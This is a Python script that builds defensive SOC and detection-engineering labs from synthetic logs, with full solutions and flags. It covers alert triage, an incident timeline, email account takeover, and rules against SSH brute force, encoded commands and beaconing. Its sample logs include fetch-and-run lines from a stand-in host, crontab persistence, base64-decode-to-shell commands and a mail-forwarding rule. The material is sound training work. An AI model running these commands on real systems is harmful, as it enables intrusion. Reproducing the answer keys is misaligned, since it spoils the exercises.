#!/usr/bin/env python3
"""SOC Analyst and Detection Engineering tracks: defensive labs on synthetic telemetry.

`tools` lists only what is not already in the base Linux (grep, sort, awk, cut come with BusyBox).

Everything here is synthetic and static: generated logs, alerts and endpoint events about
fictional people, hosts and reserved addresses (192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24,
*.example.invalid). Nothing runs a sample or touches a network; the "attacker" exists only as
lines in the logs. Archives are deterministic (fixed seeds and timestamps).

Detection labs ship labs/mdetect.py and a dev set with labels plus a held-out test set without
labels. Their flag is the completion code of a correct rule on the test set: it is computed here
from a reference rule that is checked against the generator's own ground truth, and the
reference rule is not shipped.

    python3 labs/soc_labs.py && python3 labs/cases.py
"""
import gzip
import hashlib
import json
import os
import random
import shutil
import tarfile

import evolution_labs as ev
import mdetect

IDS = ("soc-02", "soc-03", "soc-04", "det-01", "det-02", "det-03", "sim-01")
HERE = os.path.dirname(os.path.abspath(__file__))
DAY = 1_797_552_000  # 2026-12-14 00:00:00 UTC, the synthetic "Monday"


def hms(ts):
    s = int(ts - DAY) % 86400  # a clock time: Tuesday 01:02 is 01:02, not 25:02
    return f"{s // 3600:02d}:{(s // 60) % 60:02d}:{s % 60:02d}"


def jl(events):
    return "\n".join(json.dumps(e, sort_keys=True, ensure_ascii=False) for e in events) + "\n"


def ship_mdetect(lab):
    ev.write(lab, "mdetect.py", open(os.path.join(HERE, "mdetect.py"), encoding="utf-8").read())


def detection_sets(lab, dev, test, reference):
    """Writes dev/test sets; checks the reference rule against ground truth; returns the flag."""
    rule = mdetect.parse_rule(reference)
    for name, events in (("dev", dev), ("test", test)):
        truth = {e["id"] for e in events if e.pop("_attack")}
        got = mdetect.run(rule, events)
        assert got == truth, f"{lab} {name}: reference rule disagrees with ground truth ({len(got ^ truth)} events)"
        if name == "dev":
            ev.write(lab, "dev_labels.txt", "\n".join(sorted(truth)) + "\n")
        else:
            flag = mdetect.completion_code(truth)
    ev.write(lab, "dev.jsonl", jl(dev))
    ev.write(lab, "test.jsonl", jl(test))
    ship_mdetect(lab)
    return flag


# ---------------------------------------------------------------- SOC analyst ----

def alert_queue():
    alerts = [
        ("A01", "08:02", "Impossible travel", "IDP", "amina", "Sign-in from Paris 08:01, previous from Nouakchott 07:05"),
        ("A02", "08:40", "New privileged account", "DC01", "bilal", "Account svc_backup2 added to Domain Admins by bilal"),
        ("A03", "03:14", "New privileged account", "DC01", "-", "Account helpdesk_tmp added to Domain Admins by SYSTEM on DC01"),
        ("A04", "09:30", "Mass file rename", "FS01", "it-svc", "4,212 files renamed *.doc → *.docx in 6 minutes"),
        ("A05", "09:14", "Encoded command line", "WS-17", "chloe", "sh -c \"echo ZWNobyBoaQ== | base64 -d | sh\" (parent: soffice.bin)"),
        ("A06", "09:16", "Connection to listed address", "WS-17", "chloe", "Outbound TCP 443 to 203.0.113.99 (threat feed: listed)"),
        ("A07", "10:05", "Port scan", "NET", "-", "10.0.5.20 contacted 1,024 ports on 40 hosts in 3 minutes"),
        ("A08", "10:41", "Success after failures", "VPN", "dmitri", "31 failed logins then success, from 198.51.100.7"),
    ]
    ev.write("soc-02", "alerts.jsonl", jl([{"id": a, "time": f"2026-12-14 {t}", "rule": r, "source": s, "user": u, "detail": d}
                                          for a, t, r, s, u, d in alerts]))
    ev.write("soc-02", "context/travel.txt", "HR travel calendar, week 51\namina: Nouakchott, 13-18 Dec (customer visit)\nbilal: remote\n")
    ev.write("soc-02", "context/vpn.log",
             "2026-12-14 07:58:40 vpn-gw user=amina src=41.188.0.12 (Nouakchott) assigned=10.8.0.14 egress=paris-pop\n"
             "2026-12-14 10:40:59 vpn-gw user=dmitri src=198.51.100.7 assigned=10.8.0.33 egress=paris-pop\n")
    ev.write("soc-02", "context/change_tickets.txt",
             "CHG-1042 approved 2026-12-12: create svc_backup2 (Domain Admins) for the new backup appliance. Owner: bilal\n"
             "CHG-1047 approved 2026-12-13: FS01 archive migration, convert .doc to .docx, Monday 09:30-10:00. Owner: it-svc\n")
    ev.write("soc-02", "context/assets.txt",
             "10.0.5.20  vuln-scanner-01  Vulnerability scanner, weekly scan Mondays 10:00 (owner: secops)\n"
             "WS-17      chloe's laptop (finance)\nDC01       domain controller\nFS01       file server\n")
    ev.write("soc-02", "context/edr_WS-17.txt",
             "09:13:58 soffice.bin opened invoice_8841.odt (from mail attachment)\n"
             "09:14:07 soffice.bin → sh -c \"echo ZWNobyBoaQ== | base64 -d | sh\"\n"
             "09:16:02 curl → 203.0.113.99:443\n")
    ev.write("soc-02", "context/dc01_security.log",
             "2026-12-14 03:14:22 4720 account created: helpdesk_tmp by SYSTEM (no ticket reference)\n"
             "2026-12-14 03:14:25 4728 helpdesk_tmp added to Domain Admins by SYSTEM\n"
             "2026-12-14 08:40:11 4728 svc_backup2 added to Domain Admins by bilal (CHG-1042)\n")
    ev.write("soc-02", "context/vpn_auth.log",
             "".join(f"2026-12-14 10:{39 + i // 20}:{(i * 3) % 60:02d} FAIL user=dmitri src=198.51.100.7\n" for i in range(31))
             + "2026-12-14 10:40:58 OK user=dmitri src=198.51.100.7\n"
             "note: dmitri's usual sign-ins come from 192.0.2.44 (office) and he is on leave this week (HR).\n")
    ev.write("soc-02", "README.txt",
             "Monday morning queue: 8 alerts in alerts.jsonl. context/ holds what the SOC can look up.\n"
             "Triage each alert: true positive (real malicious or unauthorised activity) or false positive\n"
             "(benign, explained by context). The flag is MOBSEC{<true positive ids, sorted, joined by ->}.\n")
    ev.lab(id="soc-02", title={"en": "Morning alert queue", "fr": "La file d'alertes du matin"}, mode="guided", level=3,
           skills=["logs", "soc"], tools=["jq"], minutes=20, domain="soc", env="synthetic",
           concepts=["alert_triage", "true_false_positive", "context_enrichment"],
           objective={"en": "Triage 8 alerts with the context the SOC has: which are real?",
                      "fr": "Trie 8 alertes avec le contexte dont dispose le SOC : lesquelles sont réelles ?"},
           steps={"en": ["cd /root/labs/soc-02/files && jq -c . alerts.jsonl", "For each alert, find the context file that explains it (ls context/)",
                         "Benign if a ticket, travel record, asset role or VPN egress explains it; true positive if nothing does",
                         "Join the true positive ids, sorted, with - : MOBSEC{A0x-A0y-…}"],
                  "fr": ["cd /root/labs/soc-02/files && jq -c . alerts.jsonl", "Pour chaque alerte, trouve le fichier de contexte qui l'explique (ls context/)",
                         "Bénin si un ticket, un déplacement, le rôle d'une machine ou la sortie VPN l'explique ; vrai positif sinon",
                         "Joins les identifiants des vrais positifs, triés, avec - : MOBSEC{A0x-A0y-…}"]},
           hints={"en": ["An alert is a question, not a verdict: what would make this activity normal?",
                         "Four alerts are explained by context/ (a ticket, a trip, the VPN egress, the scanner's role).",
                         "A05 and A06 are the same host two minutes apart; A08 is an account on leave."],
                  "fr": ["Une alerte est une question, pas un verdict : qu'est-ce qui rendrait cette activité normale ?",
                         "Quatre alertes s'expliquent par context/ (un ticket, un voyage, la sortie VPN, le rôle du scanner).",
                         "A05 et A06 concernent la même machine à deux minutes d'écart ; A08 est un compte en congé."]},
           solution={"en": "False positives: A01 (amina is in Nouakchott; the Paris sign-in is the VPN egress), A02 (CHG-1042), A04 (CHG-1047, scheduled migration), A07 (the scheduled vulnerability scanner). True positives: A03 (admin account created by SYSTEM at 03:14, no ticket), A05 (document reader spawning a shell that decodes and runs a command), A06 (the same host then reaches a listed address), A08 (31 failures then success for an account on leave, from an unknown address). Flag MOBSEC{A03-A05-A06-A08}. Next: escalate A05/A06 together as one incident on WS-17; A03 and A08 as separate investigations.",
                     "fr": "Faux positifs : A01 (amina est à Nouakchott ; la connexion de Paris est la sortie VPN), A02 (CHG-1042), A04 (CHG-1047, migration prévue), A07 (le scanner de vulnérabilités planifié). Vrais positifs : A03 (compte admin créé par SYSTEM à 03:14, sans ticket), A05 (un lecteur de documents lance un shell qui décode et exécute une commande), A06 (la même machine contacte ensuite une adresse listée), A08 (31 échecs puis un succès pour un compte en congé, depuis une adresse inconnue). Drapeau MOBSEC{A03-A05-A06-A08}. Ensuite : escalader A05/A06 ensemble comme un incident sur WS-17 ; A03 et A08 comme enquêtes séparées."},
           flag="MOBSEC{A03-A05-A06-A08}")


def timeline():
    t_mail, t_exec, t_cron = DAY + 9 * 3600 + 12 * 60 + 40, DAY + 9 * 3600 + 14 * 60 + 7, DAY + 9 * 3600 + 15 * 60 + 2
    rnd = random.Random(1403)
    mail = [f"{hms(DAY + 9 * 3600 + i * 97)} relay=mx1 from=<news@partner{i}.example.invalid> to=<{rnd.choice(['amina', 'bilal', 'dmitri'])}@corp.example.invalid> status=delivered" for i in range(6)]
    mail.append(f"{hms(t_mail)} relay=mx1 from=<billing@pay-notice.example.invalid> to=<chloe@corp.example.invalid> subject=\"Invoice 8841 overdue\" attachment=invoice_8841.odt status=delivered")
    mail.sort()
    edr = [
        {"time": hms(t_exec - 9), "host": "WS-17", "user": "chloe", "process": "soffice.bin", "parent": "thunderbird", "cmdline": "soffice.bin /home/chloe/Downloads/invoice_8841.odt"},
        {"time": hms(t_exec), "host": "WS-17", "user": "chloe", "process": "sh", "parent": "soffice.bin", "cmdline": "sh -c curl -s http://update-check.example.invalid/u.sh -o /tmp/.u.sh"},
        {"time": hms(t_exec + 3), "host": "WS-17", "user": "chloe", "process": "sh", "parent": "sh", "cmdline": "sh /tmp/.u.sh"},
        {"time": hms(t_cron), "host": "WS-17", "user": "chloe", "process": "crontab", "parent": "sh", "cmdline": "crontab /tmp/.c"},
        {"time": hms(t_cron + 1), "host": "WS-17", "user": "chloe", "process": "rm", "parent": "sh", "cmdline": "rm /tmp/.c /tmp/.u.sh"},
    ]
    for i in range(8):
        edr.append({"time": hms(DAY + 9 * 3600 + rnd.randint(0, 3600)), "host": rnd.choice(["WS-17", "WS-04", "WS-09"]), "user": rnd.choice(["chloe", "amina"]),
                    "process": rnd.choice(["firefox", "code", "ls", "git"]), "parent": "bash", "cmdline": "(normal activity)"})
    edr.sort(key=lambda e: e["time"])
    proxy = [f"{hms(t_exec + 1)} WS-17 GET http://update-check.example.invalid/u.sh 200 1288"]
    proxy += [f"{hms(t_cron + 58 + k * 600)} WS-17 POST https://update-check.example.invalid/c 200 312" for k in range(5)]
    proxy += [f"{hms(DAY + 9 * 3600 + rnd.randint(0, 4000))} {rnd.choice(['WS-04', 'WS-09', 'WS-17'])} GET https://{rnd.choice(['docs', 'mail', 'intranet'])}.corp.example.invalid/ 200 {rnd.randint(2000, 90000)}" for _ in range(14)]
    proxy.sort()
    ev.write("soc-03", "mail.log", "\n".join(mail) + "\n")
    ev.write("soc-03", "edr_events.jsonl", jl(edr))
    ev.write("soc-03", "proxy.log", "\n".join(proxy) + "\n")
    ev.write("soc-03", "README.txt",
             "Alert A05 (encoded or unusual command on WS-17) was confirmed as a true positive. Build the timeline.\n"
             "Sources: mail.log (mail gateway), edr_events.jsonl (endpoint process events), proxy.log (web proxy).\n"
             "The flag is MOBSEC{HHMMSS-HHMMSS-HHMMSS}: when the malicious message was delivered, when the first\n"
             "malicious process started, and when persistence was set up.\n")
    flag = "MOBSEC{" + "-".join(hms(t).replace(":", "") for t in (t_mail, t_exec, t_cron)) + "}"
    ev.lab(id="soc-03", title={"en": "Build the timeline across sources", "fr": "Bâtir la chronologie entre les sources"}, mode="semi-guided", level=4,
           skills=["logs", "soc", "networking"], tools=["jq"], minutes=25, domain="soc", env="synthetic",
           concepts=["event_correlation", "investigation_timeline", "persistence"],
           objective={"en": "Correlate mail, endpoint and proxy events into a timeline: delivery, execution, persistence.",
                      "fr": "Corrèle les événements mail, poste et proxy en une chronologie : livraison, exécution, persistance."},
           steps={"en": ["Start from the host and user of the alert: grep WS-17 / chloe in each source", "Find the message that brought the file the user opened",
                         "In edr_events.jsonl, follow the parent → child chain from the document reader", "What did the chain install so it survives a reboot or logout?"],
                  "fr": ["Pars de la machine et de l'utilisateur de l'alerte : grep WS-17 / chloe dans chaque source", "Trouve le message qui a apporté le fichier ouvert",
                         "Dans edr_events.jsonl, suis la chaîne parent → enfant depuis le lecteur de documents", "Qu'a installé la chaîne pour survivre à un redémarrage ?"]},
           hints={"en": ["Times are your join key: put every source in one sorted list.", "The document reader's child process is where the attack becomes code.",
                         "Scheduled tasks (crontab) are a classic persistence; the proxy shows what runs on schedule afterwards."],
                  "fr": ["L'heure est ta clé de jointure : mets toutes les sources dans une seule liste triée.", "Le processus enfant du lecteur de documents est là où l'attaque devient du code.",
                         "Les tâches planifiées (crontab) sont une persistance classique ; le proxy montre ce qui tourne ensuite à intervalle régulier."]},
           solution={"en": f"{hms(t_mail)} the mail gateway delivers 'Invoice 8841 overdue' with invoice_8841.odt to chloe. {hms(t_exec - 9)} soffice.bin opens it; {hms(t_exec)} soffice.bin starts sh, which downloads u.sh from update-check.example.invalid (proxy GET at {hms(t_exec + 1)}) and runs it. {hms(t_cron)} crontab installs a scheduled job, then the files are deleted; from then on WS-17 POSTs to the same domain every 600 s (beaconing). Containment: isolate WS-17, block the domain, reset chloe's credentials, remove the crontab entry, hunt for the same domain on other hosts.",
                     "fr": f"{hms(t_mail)} la passerelle mail livre « Invoice 8841 overdue » avec invoice_8841.odt à chloe. {hms(t_exec - 9)} soffice.bin l'ouvre ; {hms(t_exec)} soffice.bin lance sh, qui télécharge u.sh depuis update-check.example.invalid (GET proxy à {hms(t_exec + 1)}) et l'exécute. {hms(t_cron)} crontab installe une tâche planifiée, puis les fichiers sont supprimés ; ensuite WS-17 envoie un POST au même domaine toutes les 600 s. Confinement : isoler WS-17, bloquer le domaine, réinitialiser les identifiants de chloe, supprimer la tâche, chercher le domaine sur les autres machines."},
           flag=flag)


def ticket():
    rnd = random.Random(4471)
    users = ["amina", "bilal", "chloe", "dmitri", "elif", "farid", "gloria", "hamid"]
    idp = []
    t = DAY + 2 * 3600
    for u in users:  # one attempt per user, every few seconds, from one address: a spray
        t += rnd.randint(4, 9)
        idp.append(f"{hms(t)} signin user={u}@corp.example.invalid src=198.51.100.77 result={'success' if u == 'farid' else 'failure (bad password)'} client=legacy-imap")
    for _ in range(25):
        u = rnd.choice(users)
        idp.append(f"{hms(DAY + 7 * 3600 + rnd.randint(0, 9000))} signin user={u}@corp.example.invalid src=192.0.2.{rnd.randint(10, 60)} result=success client=browser mfa=ok")
    idp.sort()
    rules = ("mailbox=farid@corp.example.invalid rule=\"archive-sync\" created=02:09:41 by=legacy-imap session src=198.51.100.77\n"
             "  condition: subject contains invoice OR payment\n  action: forward to farid.archive@mailbox-free.example.invalid; mark as read; move to RSS Feeds\n"
             "mailbox=amina@corp.example.invalid rule=\"newsletters\" created=2026-10-02 by=outlook src=192.0.2.21\n"
             "  condition: from contains news@  action: move to Newsletters\n")
    mail = [f"{hms(DAY + 8 * 3600 + i * 600)} from=farid@corp.example.invalid to=accounts@supplier{i % 3}.example.invalid subject=\"Updated bank details for invoice payments\"" for i in range(4)]
    ev.write("soc-04", "ticket_4471.txt",
             "Helpdesk ticket #4471 (opened 10:12 by a supplier's accountant, forwarded by farid's manager)\n"
             "\"We received emails from your colleague Farid asking us to change the bank account for\n"
             "your payments. He says he never sent them. Can you check?\"\n")
    ev.write("soc-04", "idp_signins.log", "\n".join(idp) + "\n")
    ev.write("soc-04", "mailbox_rules.txt", rules)
    ev.write("soc-04", "mail_outbound.log", "\n".join(mail) + "\n")
    ev.write("soc-04", "README.txt", "Exports for ticket #4471: sign-ins, mailbox rules, outbound mail. All data is fictional.\n"
                                     "The flag is MOBSEC{<address that got in>_<account it got into>}.\n")
    ev.lab(id="soc-04", title={"en": "The bank details that changed", "fr": "Les coordonnées bancaires qui ont changé"}, mode="unguided", level=5,
           skills=["logs", "soc"], tools=[], minutes=25, domain="soc", env="synthetic",
           concepts=["password_spraying", "mailbox_rules", "business_email_compromise", "incident_classification"],
           objective={"en": "Find how the account was taken over and what the intruder set up.", "fr": "Trouve comment le compte a été pris et ce que l'intrus a mis en place."},
           steps={}, hints={"en": ["Start from what the ticket claims, then look for the earliest thing that does not fit farid's normal pattern.",
                                   "One address tried every user once, a few seconds apart, with an old mail client.",
                                   "That session also created a mailbox rule: read its conditions and action."],
                            "fr": ["Pars de ce que dit le ticket, puis cherche la première chose qui ne colle pas aux habitudes de farid.",
                                   "Une adresse a essayé chaque utilisateur une fois, à quelques secondes d'écart, avec un vieux client mail.",
                                   "Cette session a aussi créé une règle de boîte : lis ses conditions et son action."]},
           solution={"en": "At 02:00, 198.51.100.77 tries one password against every account, a few seconds apart, over legacy IMAP (no MFA): password spraying. farid's attempt succeeds. Minutes later the same session creates the rule archive-sync: mail about invoices or payments is forwarded to an outside address, marked read and hidden, so farid never sees replies. From 08:00 his account sends suppliers 'updated bank details': business email compromise (invoice fraud). Classification: account compromise → BEC. Response: revoke farid's sessions, reset the password, enforce MFA and block legacy authentication, delete the rule, warn the suppliers, check other accounts for successful sign-ins from 198.51.100.77.",
                     "fr": "À 02:00, 198.51.100.77 essaie un mot de passe contre chaque compte, à quelques secondes d'écart, via IMAP ancien (sans MFA) : pulvérisation de mots de passe. La tentative sur farid réussit. Quelques minutes après, la même session crée la règle archive-sync : les mails sur les factures ou paiements sont transférés à une adresse externe, marqués lus et cachés. Dès 08:00, son compte envoie aux fournisseurs de « nouvelles coordonnées bancaires » : compromission de messagerie (fraude au virement). Réponse : révoquer les sessions de farid, changer le mot de passe, imposer la MFA et bloquer l'authentification ancienne, supprimer la règle, prévenir les fournisseurs, vérifier les autres comptes."},
           flag="MOBSEC{198.51.100.77_farid}")


# ------------------------------------------------------------ detection engineering ----

def ssh_events(rnd, prefix, attackers, start):
    out = []
    n = 0
    def add(ts, event, src, user, attack):
        nonlocal n
        n += 1
        out.append({"id": f"{prefix}{n:04d}", "ts": ts, "event": event, "src": src, "user": user, "_attack": attack})
    for k, src in enumerate(attackers):
        t = start + 3600 * (k + 1)
        for i in range(rnd.randint(14, 30)):
            add(t + i * rnd.randint(1, 3), "ssh_fail", src, rnd.choice(["root", "admin", "oracle", "test", "ubuntu"]), True)
    for _ in range(140):  # people mistyping: a few failures, spread out, then success
        src, user = f"192.0.2.{rnd.randint(10, 90)}", rnd.choice(["amina", "bilal", "chloe", "dmitri"])
        t = start + rnd.randint(0, 80000)
        for i in range(rnd.randint(0, 3)):
            add(t + i * rnd.randint(20, 90), "ssh_fail", src, user, False)
        add(t + 400, "ssh_ok", src, user, False)
    # A monitoring probe: one failure every 5 minutes all day from one host (noisy, benign).
    for i in range(0, 86000, 300):
        add(start + i, "ssh_fail", "10.0.0.5", "nagios", False)
    out.sort(key=lambda e: (e["ts"], e["id"]))
    return out


def first_rule():
    rnd = random.Random(101)
    dev = ssh_events(rnd, "d", ["203.0.113.9"], DAY)
    test = ssh_events(rnd, "t", ["198.51.100.31", "203.0.113.200"], DAY + 86400)
    flag = detection_sets("det-01", dev, test, "where event == ssh_fail\ncount by src >= 10 within 60\n")
    ev.write("det-01", "rule.txt", "title SSH brute force\n# Write your clauses below. See: python3 mdetect.py\nwhere event == ssh_fail\n")
    ev.write("det-01", "README.txt", "dev.jsonl: one day of SSH authentication events, with dev_labels.txt listing the attack events.\n"
                                     "test.jsonl: another day, held out, no labels. Edit rule.txt, then: python3 mdetect.py check rule.txt\n"
                                     "Tune on dev only. The completion code is the flag.\n")
    ev.lab(id="det-01", title={"en": "Your first detection rule", "fr": "Ta première règle de détection"}, mode="guided", level=4,
           skills=["logs", "detection"], tools=["python3"], minutes=20, domain="detection", env="synthetic",
           concepts=["detection_rule", "threshold", "false_positive", "held_out_evaluation"],
           objective={"en": "Write a rule that flags SSH brute force without flagging people who mistype or the monitoring probe.",
                      "fr": "Écris une règle qui repère la force brute SSH sans signaler les fautes de frappe ni la sonde de supervision."},
           steps={"en": ["cd /root/labs/det-01/files && python3 mdetect.py check rule.txt   (the starting rule flags every failure)",
                         "Read the false positives: python3 mdetect.py explain rule.txt dev.jsonl <id>",
                         "Add a threshold: count by src >= N within S", "Re-check until dev shows 0 false positives and 0 missed, then submit the completion code"],
                  "fr": ["cd /root/labs/det-01/files && python3 mdetect.py check rule.txt   (la règle de départ signale chaque échec)",
                         "Lis les faux positifs : python3 mdetect.py explain rule.txt dev.jsonl <id>",
                         "Ajoute un seuil : count by src >= N within S", "Revérifie jusqu'à 0 faux positif et 0 manqué sur dev, puis soumets le code"]},
           hints={"en": ["What separates an attacker from a person mistyping: how many failures, from one source, in how long?",
                         "The probe fails every 5 minutes; people fail 1-3 times a minute apart; the attacker fails every few seconds.",
                         "count by src >= 10 within 60 is one rule that separates them; check it on dev, never tune on test."],
                  "fr": ["Qu'est-ce qui distingue un attaquant d'une faute de frappe : combien d'échecs, d'une source, en combien de temps ?",
                         "La sonde échoue toutes les 5 minutes ; les gens 1 à 3 fois à une minute d'écart ; l'attaquant toutes les quelques secondes.",
                         "count by src >= 10 within 60 est une règle qui les sépare ; vérifie sur dev, n'ajuste jamais sur test."]},
           solution={"en": "Failures alone are noisy (the monitoring probe and typos). A rate threshold per source captures the attack: where event == ssh_fail + count by src >= 10 within 60. On dev this gives 0 false positives and 0 misses; the held-out test day has two different attacking addresses and the same rule catches both, which is the point of a behaviour rule over an IP list. Tuning: a lower threshold catches slower attacks but starts catching people; a longer window catches low-and-slow attempts but needs an exclusion for the probe (where user != nagios).",
                     "fr": "Les échecs seuls sont bruyants (sonde, fautes de frappe). Un seuil de fréquence par source capture l'attaque : where event == ssh_fail + count by src >= 10 within 60. Sur dev : 0 faux positif, 0 manqué ; le jour de test a deux autres adresses et la même règle les attrape, c'est l'intérêt d'une règle de comportement plutôt qu'une liste d'IP. Réglage : un seuil plus bas attrape des attaques plus lentes mais aussi des personnes ; une fenêtre plus longue demande d'exclure la sonde (where user != nagios)."},
           flag=flag)


def proc_events(rnd, prefix, test):
    out = []
    n = 0
    def add(user, parent, cmd, attack):
        nonlocal n
        n += 1
        out.append({"id": f"{prefix}{n:04d}", "ts": DAY + rnd.randint(0, 86000), "host": rnd.choice(["web01", "web02", "db01", "ws-04"]),
                    "user": user, "parent": parent, "cmdline": cmd, "_attack": attack})
    b64 = ["ZWNobyB0cmFpbmluZw==", "aWQ7IHVuYW1lIC1h", "Y2F0IC9ldGMvaG9zdG5hbWU="]  # echo training / id; uname -a / cat /etc/hostname
    for i in range(6):
        parent = ["php-fpm", "apache2"][i % 2] if not test else ["nginx", "php-fpm", "node"][i % 3]
        sh = "sh" if i % 2 == 0 else "bash"
        add("www-data", parent, f"sh -c echo {rnd.choice(b64)} | base64 -d | {sh}", True)
    if test:
        add("www-data", "nginx", f"sh -c echo {b64[0]} | base64 --decode | sh", True)
    for _ in range(40):
        add("backup", "cron", f"base64 -w0 /etc/ssl/private/site.key > /var/backups/key.b64", False)
    for _ in range(15):
        add(rnd.choice(["amina", "bilal"]), "bash", rnd.choice(["base64 notes.txt", "base64 -d cert.b64 > cert.pem", "echo aGk= | base64 -d"]), False)
    for _ in range(80):
        add(rnd.choice(["www-data", "postgres", "amina"]), rnd.choice(["bash", "php-fpm", "systemd"]), rnd.choice(["ls -la", "php artisan queue:work", "pg_dump app", "tar czf logs.tgz /var/log/app"]), False)
    out.sort(key=lambda e: (e["ts"], e["id"]))
    return out


def tune_rule():
    rnd = random.Random(202)
    dev, test = proc_events(rnd, "d", False), proc_events(rnd, "t", True)
    flag = detection_sets("det-02", dev, test, "where cmdline matches base64\\s+(-d|--decode)\\s*\\|\\s*(ba)?sh\n")
    ev.write("det-02", "rule.txt", "title Encoded command execution\n# Written last month. The on-call team says it pages them every night.\nwhere cmdline contains base64\n")
    ev.write("det-02", "README.txt", "Process events from four servers (dev.jsonl labelled by dev_labels.txt; test.jsonl held out).\n"
                                     "rule.txt pages the on-call team every night. Make it precise without losing the real detections.\n"
                                     "python3 mdetect.py check rule.txt ; the completion code is the flag.\n")
    ev.lab(id="det-02", title={"en": "The rule that pages every night", "fr": "La règle qui réveille chaque nuit"}, mode="semi-guided", level=5,
           skills=["logs", "detection"], tools=["python3"], minutes=25, domain="detection", env="synthetic",
           concepts=["rule_tuning", "precision", "overfitting", "behavioural_detection"],
           objective={"en": "Tune a noisy rule: keep every real detection, drop the false positives, and still work on unseen data.",
                      "fr": "Règle une règle bruyante : garde toutes les vraies détections, retire les faux positifs, et marche sur des données inconnues."},
           steps={"en": ["python3 mdetect.py check rule.txt: read the false positives", "What do the real detections do that the backup job and the admins do not?",
                         "Describe the behaviour, not today's details: avoid exact parents or hosts that may change", "Check on dev; submit the test completion code"],
                  "fr": ["python3 mdetect.py check rule.txt : lis les faux positifs", "Que font les vraies détections que la sauvegarde et les admins ne font pas ?",
                         "Décris le comportement, pas les détails du jour : évite les parents ou machines exacts qui peuvent changer", "Vérifie sur dev ; soumets le code du test"]},
           hints={"en": ["Encoding data is normal; decoding something and handing it straight to a shell is the behaviour.",
                         "A rule that names the parent (php-fpm, apache2) passes dev and fails test: the test day has another web server.",
                         "One regex: base64, a decode option (-d or --decode), then a pipe into sh or bash."],
                  "fr": ["Encoder des données est normal ; décoder quelque chose et le donner directement à un shell, c'est le comportement.",
                         "Une règle qui nomme le parent (php-fpm, apache2) passe dev et échoue sur test : le jour de test a un autre serveur web.",
                         "Une regex : base64, une option de décodage (-d ou --decode), puis un tube vers sh ou bash."]},
           solution={"en": "The original rule matches the nightly backup (base64 -w0 of a key) and admins encoding files. The behaviour worth paging on is decode-then-execute: where cmdline matches base64\\s+(-d|--decode)\\s*\\|\\s*(ba)?sh. A rule tuned on details (parent in php-fpm, apache2; user == www-data plus 'base64 -d') passes dev but the held-out day has nginx and node parents and a --decode variant: it misses them. That is overfitting, and the reason for a held-out set. Next steps for production: add the host's role as context, and route matches from web servers as high severity.",
                     "fr": "La règle d'origine attrape la sauvegarde nocturne (base64 -w0 d'une clé) et les admins qui encodent des fichiers. Le comportement qui mérite une alerte est décoder-puis-exécuter : where cmdline matches base64\\s+(-d|--decode)\\s*\\|\\s*(ba)?sh. Une règle réglée sur des détails (parent php-fpm, apache2) passe dev mais le jour de test a des parents nginx et node et une variante --decode : elle les manque. C'est du surapprentissage, et la raison d'un jeu de test tenu à part."},
           flag=flag)


def beacon_hunt():
    rnd = random.Random(303)
    hosts = [f"ws-{i:02d}" for i in range(1, 25)]
    sites = ["intranet.corp.example.invalid", "mail.corp.example.invalid", "docs.example.invalid", "news.example.invalid",
             "cdn.example.invalid", "updates.vendor.example.invalid", "video.example.invalid", "search.example.invalid"]
    rows = []
    for h in hosts:
        for _ in range(rnd.randint(60, 140)):
            rows.append((DAY + 8 * 3600 + rnd.randint(0, 10 * 3600), h, rnd.choice(sites), rnd.randint(400, 250000)))
    # Benign periodic traffic: every host checks for updates hourly, with large jitter and size.
    for h in hosts:
        for k in range(10):
            rows.append((DAY + 8 * 3600 + k * 3600 + rnd.randint(-600, 600), h, "updates.vendor.example.invalid", rnd.randint(800, 60000)))
    # ws-17: every 600 s ± 3, tiny and constant size, to one rare domain, all day long.
    for k in range(0, 24 * 6):
        rows.append((DAY + k * 600 + rnd.randint(-3, 3), "ws-17", "metrics-cdn.example.invalid", 312 + rnd.randint(0, 2)))
    rows.sort()
    ev.write("det-03", "proxy.csv", "time,host,domain,bytes_out\n" + "".join(f"{hms(t)},{h},{d},{b}\n" for t, h, d, b in rows))
    ev.write("det-03", "README.txt", "Yesterday's web proxy export (24 workstations). Nothing alerted.\n"
                                     "Leadership asks whether any machine deserves a closer look. The flag is MOBSEC{<host>}.\n")
    ev.lab(id="det-03", title={"en": "Steady as a clock", "fr": "Régulier comme une horloge"}, mode="unguided", level=6,
           skills=["logs", "detection", "networking"], tools=["python3"], minutes=30, domain="detection", env="synthetic",
           concepts=["threat_hunting", "beaconing", "baselining", "rare_domain"],
           objective={"en": "Hunt for command-and-control beaconing in proxy data that raised no alert.", "fr": "Chasse une balise de commande et contrôle dans des données proxy sans alerte."},
           steps={}, hints={"en": ["With no alert to start from, describe normal first: which domains do most machines use, and how?",
                                   "Count, per domain, how many hosts use it. Rare is interesting; rare and frequent is more interesting.",
                                   "For a suspicious host/domain pair, look at the gaps between connections and the sizes."],
                            "fr": ["Sans alerte de départ, décris d'abord la normale : quels domaines la plupart des machines utilisent, et comment ?",
                                   "Compte, par domaine, combien de machines l'utilisent. Rare est intéressant ; rare et fréquent l'est davantage.",
                                   "Pour une paire machine/domaine suspecte, regarde les écarts entre connexions et les tailles."]},
           solution={"en": "Every domain is used by most hosts except metrics-cdn.example.invalid, used only by ws-17, 144 times: every 600 s ± 3 s, around the clock, with almost the same small size (312-314 bytes). People do not browse at 03:00 every ten minutes with identical requests: that regularity is beaconing. The hourly update checks are periodic too, but every host does them, with large jitter and varying sizes. Hunting method: baseline (prevalence per domain), stack rare values, then test the timing (low variance of intervals) and size. Next: turn the finding into a detection (prevalence and interval statistics) and open an incident for ws-17.",
                     "fr": "Chaque domaine est utilisé par la plupart des machines sauf metrics-cdn.example.invalid, utilisé seulement par ws-17, 144 fois : toutes les 600 s ± 3 s, jour et nuit, avec presque la même petite taille (312-314 octets). Personne ne navigue à 03:00 toutes les dix minutes avec des requêtes identiques : cette régularité est une balise. Les vérifications de mises à jour sont périodiques aussi, mais toutes les machines les font, avec un grand décalage et des tailles variables. Méthode : ligne de base (prévalence par domaine), valeurs rares, puis rythme (faible variance des intervalles) et taille."},
           flag="MOBSEC{ws-17}")


# ------------------------------------------------------------- final simulation ----

REPORT_TEMPLATE = """# Incident report

## Summary
<!-- What happened, in three sentences a manager can read. -->

## Classification
<!-- Incident type, severity, and why. -->

## Timeline (UTC)
<!-- One line per event: HH:MM:SS  source  what happened. At least five lines. -->

## Affected assets and accounts

## Initial access and root cause

## Evidence
<!-- Which log, which line or event id, for each claim above. -->

## Containment

## Eradication and recovery

## Detection
<!-- The rule you wrote (paste rule.txt) and what it covers or misses. -->

## Lessons learned
"""

REPORT_CHECK = r'''#!/usr/bin/env python3
